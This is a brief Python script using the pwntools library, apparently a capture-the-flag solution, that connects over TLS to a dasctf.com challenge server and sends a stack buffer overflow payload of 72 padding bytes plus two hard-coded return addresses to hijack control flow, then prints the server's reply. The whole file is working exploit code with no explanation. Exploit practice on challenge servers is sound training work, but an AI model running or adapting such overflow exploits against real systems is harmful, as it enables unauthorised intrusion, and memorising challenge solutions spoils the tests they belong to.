from pwn import*
p=remote("5fe5a4712624ea884b1a38f8.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="5fe5a4712624ea884b1a38f8.tcp-ctf2.dasctf.com")
payload=b'A'*72+p64(0x40061c)+p64(0x40060d)
p.sendline(payload)
print(p.recvall(timeout=3).decode(errors="replace"))
